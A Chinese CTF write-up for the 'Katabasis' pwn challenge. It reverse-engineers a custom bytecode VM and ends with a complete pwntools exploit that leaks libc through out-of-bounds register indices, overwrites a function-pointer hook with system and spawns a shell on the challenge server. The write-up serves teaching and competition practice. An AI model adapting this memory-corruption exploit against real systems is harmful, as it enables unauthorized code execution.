---
title: "Katabasis｜极客大挑战 WP"
date: "2026-12-12T00:00:00+08:00"
draft: false
summary: "第十七届极客大挑战 Pwn / Week2，Katabasis 解题记录。"
description: "第十七届极客大挑战 · Pwn / Week2"
author: "Shamirsol / Stimecho"
categories: ["日常学习"]
tags: ["CTF", "Pwn", "极客大挑战"]
competition: "geek-17"
competition_order: 11
challenge: "Katabasis"
discipline: "Pwn"
week: "Week2"
ShowToc: true
ShowPostNavLinks: true
---

意识到截图有些麻烦，我还是写字为主吧，保护与架构：

```python
Arch:     amd64-64-little
RELRO:    Partial RELRO
Stack:    Canary found
NX:       NX enabled
PIE:      No PIE (0x400000)
```

No PIE 意味着全局地址全是固定的，有这个的话这题让人赏心悦目。Partial RELRO 意味着 GOT 可写（这条是备用路线，本题用不上）。导入表里除了 read/write/setvbuf/strlen，还有一个有些陌生的 dlsym，据说它通常是"给一个 libc 地址"的提示

![Katabasis 解题截图 1](dc1601ba6793be942f4b5ccc3f1cdbab.png)

有这么多东西，应该是VM，程序自己实现了一个很小的虚拟机(VM)。菜单四个操作：1 load（提交一段程序）、2 run（运行）、3 state（看寄存器）、4 reset，主循环在main函数里面。而run函数中这一段代码是后文漏洞利用的核心，也就是每执行一次，会调用g_arena中存的函数指针，参数固定为edi = 0x404328

![Katabasis 解题截图 2](07668c9724668bb60220bce522bca227.png)

指令怎么编码的，操作码我是如何查出来的？

看这里截图：

![Katabasis 解题截图 3](1f94942963dd08409207170f970b99fd.png)

截的有点多了，没事我可以复制我要狡辩的是那边的汇编

```python
40163a: movzx edx, BYTE [rax+0x405361]   ; 第1字节 -> 寄存器a
401641: movzx r14d, BYTE [rax+0x405362]  ; 第2字节 -> 寄存器b
401649: movzx ebx, BYTE [rax+0x405364]   ; 第4字节 -> imm 高8位
401656: shl   ebx, 8
401659: movzx eax, BYTE [rax+0x3]        ; 第3字节 -> imm 低8位
40165d: or    ebx, eax                   ; bx = 16位立即数
```

先看这里，这里可以看出指令如何解码，也就是：

[ 操作码, 寄存器a, 寄存器b, 立即数低字节, 立即数高字节, 0 ]

可以看到这里用到了操作码，这个可以在：

```python
401676: cmp  BYTE [rcx+0x405360], 0x42   ; 操作码 > 0x42 就报错
40167d: ja   401b2e
401683: movzx eax, BYTE [rcx+0x405360]   ; eax = 操作码
40168a: jmp  QWORD [rax*8+0x4020a8]      ; 跳到 表[操作码]
```

跳转表基址 0x4020a8，每个操作码占 8 字节。用 .rodata 段里的原始字节，按 0x4020a8 + 操作码*8直接查，查到四个我们要用的指令我写在下面：

| 操作码 | 表内地址 = 0x4020a8 + op×8 | 表项值(处理器地址) | 该指令的作用 |
| --- | --- | --- | --- |
| 0x00 | 0x4020a8 | 0x401b33 | 结束执行，打印 rc，回到菜单（HALT） |
| 0x25 | 0x4021d0 | 0x401995 | *(u64*)(reg[a] + imm) = reg[b]（STQ） |
| 0x30 | 0x402228 | 0x4019d5 | reg[a] = 从stdin读8字节（IMM64） |
| 0x33 | 0x402240 | 0x401aa4 | write(1, &reg[b], 8)（OUT8） |

然后我们看看g_arena存了什么：

![Katabasis 解题截图 4](aa28bcacc5311abb7debf814ad290c79.png)

这么空，肯定觉得啥也没有对吧，那你中计了：

![Katabasis 解题截图 5](f1ffa69e482989992841109759c4cbc0.png)

看看这块汇编，我把重点写出来：

```python
401482: mov     cs:g_arena, offset null_hook   ; 钩子null_hook
401492: mov     rsi, ds:names_0[rbx] ; name   ; 符号名(setvbuf/strlen/write/read)
40149e: call dlsym                  ; 解析出真实地址
4014a3: mov     ds:qword_404088[rbx], rax   ; 存进 g_arena
```

感觉这里动调的话应该很容易看出来，额，什么叫我静态分析完了才想到能动调…

![Katabasis 解题截图 6](96a9ad6331c1e50fc43ac0b6ba711c5c.png)

总之其循环dlsym解析出了setvbuf，strlen，write，read四个函数，依次存进 0x404088，而根据0x401414处的汇编代码：lea rax, [rax*8 + 0x4040a8]可知寄存器数组基址是0x4040a8，所以reg[-1]是read地址，reg[-2]是write地址，reg[-5] = hook，reg[-5]是从前文中STQ函数得出的，的那思路就很显然了，我先根据reg[-1]与reg[-2]泄露libc基址，然后把算出来的system写进hook，然后再run一次调用hook即可，当时的edi是0x404328，我把/bin/sh提前写在那里即可

但是VM题真的好费眼睛，你可以看到我的WP里面写的那叫一个一气呵成，实际上这题我写的时候光是静态分析就花费了N个小时

exp:

```python
from pwn import *
context(arch = 'amd64' , os = 'Linux')
e = ELF('./chall')
libc = ELF('./libc.so.6')
io = remote('nc1.ctfplus.cn', 48588)

MENU = b'0 exit\n> '
OUT8 = 0x33
IMM64 = 0x30
STQ = 0x25
HALT = 0x00
ARENA = e.sym['g_arena'] + 0x2a8

# 每条 6 字节指令:[op, a, b, imm-lo, imm-hi, 0],立即数按符号字节拆
code1 = flat(
    bytes([OUT8, 0, (-1) & 0xff, 0, 0, 0]),
    bytes([OUT8, 0, (-2) & 0xff, 0, 0, 0]),
    bytes([HALT, 0, 0, 0, 0, 0]),
).ljust(0x180, b'\x00')

io.recvuntil(MENU)
io.send(b'\x31'.ljust(8, b'\x00'))
io.send(code1)
io.recvuntil(MENU)
io.send(b'\x32'.ljust(8, b'\x00'))

leak = io.recv(16)
read_addr = u64(leak[:8])
write_addr = u64(leak[8:])
libc_base = read_addr - libc.sym['read']
system_addr = libc_base + libc.sym['system']
io.recvuntil(b'rc 0\n')

# 第二条:用负索引把 system 地址写进 hook 槽
code2 = flat(
    bytes([IMM64, 0, 0, 0, 0, 0]),
    bytes([IMM64, 1, 0, 0, 0, 0]),
    bytes([STQ, 0, 1, 0, 0, 0]),
    bytes([IMM64, (-5) & 0xff, 0, 0, 0, 0]),
    bytes([HALT, 0, 0, 0, 0, 0]),
).ljust(0x180, b'\x00')

binsh = u64(b'/bin/sh\x00')
args = flat(ARENA, binsh, system_addr)

io.recvuntil(MENU)
io.send(b'\x31'.ljust(8, b'\x00'))
io.send(code2)
io.recvuntil(MENU)
io.send(b'\x32'.ljust(8, b'\x00'))
io.send(args)
io.recvuntil(b'rc 0\n')

io.recvuntil(MENU)
io.send(b'\x32'.ljust(8, b'\x00'))
io.interactive()
```

写完后感觉VM也没什么，说是操作码什么的其实感觉还是个程序，也许系统本身就是一个巨大的程序？
